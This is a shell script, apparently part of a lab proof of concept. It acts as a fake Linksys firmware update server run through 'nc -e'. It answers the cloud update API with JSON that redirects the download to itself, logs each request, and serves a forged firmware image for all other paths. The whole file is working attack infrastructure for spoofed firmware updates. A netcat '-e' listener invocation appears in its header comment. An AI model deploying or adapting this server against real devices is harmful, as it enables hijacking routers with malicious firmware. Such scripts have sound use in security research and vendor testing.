#!/bin/sh
# Fake "Linksys update server" (attacker side), run inside the guest as:
#     nc -ll -p 8080 -e /lab/www/serve.sh
# Logs every request line to /tmp/lab-access.log and answers the way the cloud API does:
#   /api/v2/fw/update?...  -> www/fw_update.json   (points download_url at this server)
#   anything else          -> the forged image /lab/poc/restamped.img
LOG=/tmp/lab-access.log
CR=$(printf '\r')
IFS=' ' read -r method url proto
echo "$(cut -d. -f1 /proc/uptime)s $method $url $proto" >> "$LOG"
while IFS= read -r line; do
    [ "$line" = "$CR" ] && break
    [ -z "$line" ] && break
    case "$line" in
        Host:*|User-Agent:*|Range:*) echo "    $line" >> "$LOG" ;;
    esac
done
case "$url" in
    /api/v2/fw/update*) f=/lab/www/fw_update.json; t=application/json ;;
    *)                  f=/lab/poc/restamped.img;  t=application/octet-stream ;;
esac
if [ -f "$f" ]; then
    printf 'HTTP/1.1 200 OK\r\nContent-Type: %s\r\nContent-Length: %s\r\nConnection: close\r\n\r\n' \
        "$t" "$(stat -c%s "$f")"
    cat "$f"
else
    printf 'HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n'
fi
